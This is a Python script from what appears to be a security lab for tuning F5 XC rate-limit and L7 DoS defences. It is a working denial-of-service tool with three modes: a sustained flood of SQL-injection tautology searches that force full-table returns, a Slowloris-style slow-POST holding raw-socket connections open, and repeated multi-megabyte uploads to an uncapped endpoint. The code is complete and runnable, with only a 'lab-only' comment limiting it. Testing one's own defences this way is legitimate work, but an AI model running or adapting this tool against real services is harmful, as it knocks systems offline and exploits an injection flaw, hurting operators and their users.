"""
sustained_dos.py — a sustained, tunable L7 load generator for rate-limit and
DoS-mitigation tuning.

Where app_dos.py fires one bounded burst and stops, this holds a *steady* rate
for a duration, so you can leave it running while you dial an F5 XC rate-limiting
or L7 DoS policy from monitor to blocking and watch the effect live. It prints a
refreshing table: for each attack lane, requests sent, 2xx (got through), 429
(rate-limited — your policy working), 403 (blocked), other 4xx, 5xx and errors,
plus the achieved rate.

Three lanes, pick with --lane (default: all):

  flood        A steady rate of the expensive SQLi-tautology search — each hit
               makes the DB return the whole table. Classic volumetric L7 DoS
               against an unthrottled endpoint. This is the lane to point a
               request-rate / per-client rate-limit policy at.
  slowpost     Slowloris-style: open POSTs to the KYC upload (which has NO size
               cap — see services/kyc) and dribble the body out a few bytes at a
               time, holding each connection open for seconds. Exhausts
               connection slots rather than bandwidth; the signal is concurrent
               long-lived requests, which L7 DoS / slow-request protection
               catches and a naive req/s limit misses.
  bigbody      A steady trickle of large uploads to the same uncapped endpoint —
               each request POSTs several MB. Stresses the request-size path; the
               fix is an XC request-body size limit.

F5 XC categories: App-layer (L7) DoS, request-rate limiting, slow-request
                  protection, request-size limiting.

Usage:
    python3 attacks/sustained_dos.py                                   # all lanes, 60s, modest rate
    python3 attacks/sustained_dos.py --duration 300 --rate 40          # 40 req/s of flood for 5 min
    python3 attacks/sustained_dos.py --lane flood --rate 60 --concurrency 32
    python3 attacks/sustained_dos.py --lane slowpost --slow-conns 50 --slow-seconds 20
    python3 attacks/sustained_dos.py --lane bigbody --body-mb 8 --rate 10

Deliberately bounded by default (modest rate, short duration, per-request
timeouts) so it spikes a lab without wedging a laptop. Raise the flags for a
heavier test — against infrastructure you own. Lab-only.
"""

from __future__ import annotations

import argparse
import os
import socket
import ssl
import sys
import threading
import time
from collections import defaultdict
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urlparse

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from config import BASE_URL, SEEDED_USERS, auth_headers, login, make_client

EXPENSIVE_PAYLOAD = "x%' OR '1'='1' -- "  # forces a full-table scan+return each hit
SEARCH_PATH = "/api/accounts/accounts/search"
KYC_UPLOAD_PATH = "/api/kyc/kyc/upload"

LANES = ("flood", "slowpost", "bigbody")

# A single shared stats table, guarded by a lock. Keys are lane names; values are
# Counters of outcome -> count.
_lock = threading.Lock()
_stats: dict[str, defaultdict] = {lane: defaultdict(int) for lane in LANES}
_stop = threading.Event()


def _record(lane: str, outcome: str) -> None:
    with _lock:
        _stats[lane][outcome] += 1


def _classify(status: int) -> str:
    if status == 429:
        return "429"
    if status == 403:
        return "403"
    if 200 <= status < 300:
        return "2xx"
    if 500 <= status < 600:
        return "5xx"
    if 400 <= status < 500:
        return "4xx"
    return "other"


# ---------------------------------------------------------------------------
# flood + bigbody: paced request lanes over a shared httpx client
# ---------------------------------------------------------------------------


def flood_worker(client, hdrs: dict, interval: float) -> None:
    while not _stop.is_set():
        start = time.time()
        try:
            r = client.get(SEARCH_PATH, headers=hdrs, params={"q": EXPENSIVE_PAYLOAD})
            _record("flood", _classify(r.status_code))
        except Exception:  # noqa: BLE001
            _record("flood", "err")
        _pace(start, interval)


def bigbody_worker(client, hdrs: dict, interval: float, body_mb: int) -> None:
    blob = b"A" * (body_mb * 1024 * 1024)
    while not _stop.is_set():
        start = time.time()
        files = {"file": ("big.bin", blob, "application/octet-stream")}
        data = {"doc_type": "id_card"}
        try:
            r = client.post(KYC_UPLOAD_PATH, headers=hdrs, data=data, files=files)
            _record("bigbody", _classify(r.status_code))
        except Exception:  # noqa: BLE001
            _record("bigbody", "err")
        _pace(start, interval)


def _pace(start: float, interval: float) -> None:
    """Sleep so each worker fires at ~1/interval req/s, honouring the stop flag."""
    if interval <= 0:
        return
    remaining = interval - (time.time() - start)
    while remaining > 0 and not _stop.is_set():
        time.sleep(min(remaining, 0.25))
        remaining = interval - (time.time() - start)


# ---------------------------------------------------------------------------
# slowpost: raw sockets, bodies dribbled out to hold connections open
# ---------------------------------------------------------------------------


def slowpost_worker(token: str, slow_seconds: float, chunk_bytes: int) -> None:
    """Open a POST to the uncapped KYC upload and send the body a sip at a time.

    Uses a raw socket rather than httpx so the body can be trickled: announce a
    large Content-Length, then send a few bytes every second, holding the
    connection open and a server worker busy for `slow_seconds`.
    """
    parsed = urlparse(BASE_URL)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)

    # A multipart body we will send very slowly. Content-Length is honest-ish but
    # large, so the server keeps waiting for the rest.
    boundary = "----nimbuslslow"
    head = (
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"doc_type\"\r\n\r\nid_card\r\n"
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"slow.bin\"\r\n"
        f"Content-Type: application/octet-stream\r\n\r\n"
    ).encode()
    tail = f"\r\n--{boundary}--\r\n".encode()
    # Pretend we will send a big payload between head and tail.
    announced_body = len(head) + chunk_bytes * int(slow_seconds) + len(tail)

    request_line = (
        f"POST {KYC_UPLOAD_PATH} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Authorization: Bearer {token}\r\n"
        f"Content-Type: multipart/form-data; boundary={boundary}\r\n"
        f"Content-Length: {announced_body}\r\n"
        f"Connection: keep-alive\r\n\r\n"
    ).encode()

    sock = None
    try:
        raw = socket.create_connection((host, port), timeout=8)
        if parsed.scheme == "https":
            ctx = ssl.create_default_context()
            sock = ctx.wrap_socket(raw, server_hostname=host)
        else:
            sock = raw
        sock.sendall(request_line)
        sock.sendall(head)
        deadline = time.time() + slow_seconds
        while time.time() < deadline and not _stop.is_set():
            sock.sendall(b"A" * chunk_bytes)
            time.sleep(1.0)
        sock.sendall(tail)
        # Read whatever status line the server (or XC) returns.
        sock.settimeout(5)
        resp = sock.recv(64).decode("latin-1", "replace")
        status = 0
        if resp.startswith("HTTP/"):
            try:
                status = int(resp.split(" ", 2)[1])
            except (IndexError, ValueError):
                status = 0
        _record("slowpost", _classify(status) if status else "err")
    except Exception:  # noqa: BLE001
        # A reset/timeout mid-trickle is itself the interesting outcome: either
        # the origin gave up or XC cut the slow connection.
        _record("slowpost", "err")
    finally:
        if sock is not None:
            try:
                sock.close()
            except OSError:
                pass


# ---------------------------------------------------------------------------
# live table
# ---------------------------------------------------------------------------

COLS = ("2xx", "429", "403", "4xx", "5xx", "other", "err")


def render(elapsed: float, lanes: list[str]) -> str:
    lines = [
        f"  t={elapsed:5.0f}s   "
        + "lane".ljust(10)
        + "".join(c.rjust(7) for c in COLS)
        + "total".rjust(9)
        + "req/s".rjust(8)
    ]
    with _lock:
        for lane in lanes:
            row = _stats[lane]
            total = sum(row.values())
            rps = total / elapsed if elapsed else 0
            lines.append(
                "          " + lane.ljust(10)
                + "".join(str(row.get(c, 0)).rjust(7) for c in COLS)
                + str(total).rjust(9)
                + f"{rps:7.1f}"
            )
    return "\n".join(lines)


def main() -> int:
    ap = argparse.ArgumentParser(description="Sustained, tunable L7 DoS / rate-limit load generator.")
    ap.add_argument("--lane", default="all", choices=("all",) + LANES)
    ap.add_argument("--duration", type=float, default=60, help="seconds to run (default: 60)")
    ap.add_argument("--rate", type=float, default=20,
                    help="target req/s for the flood/bigbody lanes (default: 20)")
    ap.add_argument("--concurrency", type=int, default=16,
                    help="worker threads for the flood lane (default: 16)")
    ap.add_argument("--user", default="alice", choices=list(SEEDED_USERS))
    ap.add_argument("--body-mb", type=int, default=4, help="MB per request in the bigbody lane")
    ap.add_argument("--slow-conns", type=int, default=20,
                    help="concurrent slow connections in the slowpost lane")
    ap.add_argument("--slow-seconds", type=float, default=15,
                    help="how long each slowpost connection is held open")
    ap.add_argument("--slow-chunk", type=int, default=16, help="bytes per slowpost tick")
    args = ap.parse_args()

    lanes = list(LANES) if args.lane == "all" else [args.lane]

    print(f"Target: {BASE_URL}")
    print(f"lanes: {', '.join(lanes)}   duration: {args.duration:.0f}s")
    print("lab-only — sustained load. Leave it running while you tune an XC "
          "rate-limit / L7 DoS policy and watch 429/403 climb.\n")

    with make_client() as client:
        token, _ = login(client, SEEDED_USERS[args.user]["email"], SEEDED_USERS[args.user]["password"])
        hdrs = auth_headers(token)

        pools: list[ThreadPoolExecutor] = []
        threads: list[threading.Thread] = []

        # flood: N paced workers splitting the target rate.
        if "flood" in lanes:
            n = max(1, args.concurrency)
            interval = n / args.rate if args.rate > 0 else 0
            pool = ThreadPoolExecutor(max_workers=n)
            for _ in range(n):
                pool.submit(flood_worker, client, hdrs, interval)
            pools.append(pool)

        # bigbody: a few workers at the target rate (each request is heavy).
        if "bigbody" in lanes:
            n = max(1, min(4, args.concurrency))
            interval = n / args.rate if args.rate > 0 else 0
            pool = ThreadPoolExecutor(max_workers=n)
            for _ in range(n):
                pool.submit(bigbody_worker, client, hdrs, interval, args.body_mb)
            pools.append(pool)

        # slowpost: a reaper that keeps `slow-conns` long-lived connections alive.
        if "slowpost" in lanes:
            def slow_reaper():
                sp_pool = ThreadPoolExecutor(max_workers=args.slow_conns)
                while not _stop.is_set():
                    sp_pool.submit(slowpost_worker, token, args.slow_seconds, args.slow_chunk)
                    # Stagger launches so connections overlap rather than march in lockstep.
                    time.sleep(max(0.05, args.slow_seconds / max(1, args.slow_conns)))
                sp_pool.shutdown(wait=False)

            t = threading.Thread(target=slow_reaper, daemon=True)
            t.start()
            threads.append(t)

        start = time.time()
        try:
            while time.time() - start < args.duration:
                time.sleep(2)
                elapsed = time.time() - start
                # Redraw in place-ish: clear a few lines and reprint.
                print("\033[2J\033[H" if sys.stdout.isatty() else "", end="")
                print(f"Target: {BASE_URL}   lanes: {', '.join(lanes)}")
                print(render(elapsed, lanes))
        except KeyboardInterrupt:
            print("\n(interrupted)")
        finally:
            _stop.set()
            for pool in pools:
                pool.shutdown(wait=False)

    elapsed = time.time() - start
    print("\n--- final ---")
    print(render(elapsed, lanes))
    print("\n429 = rate-limited, 403 = blocked: both are your XC policy working. "
          "A high 2xx on the attack lanes against an undefended lab is the "
          "'before'. Watch those move to 429/403 as you enable mitigation.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
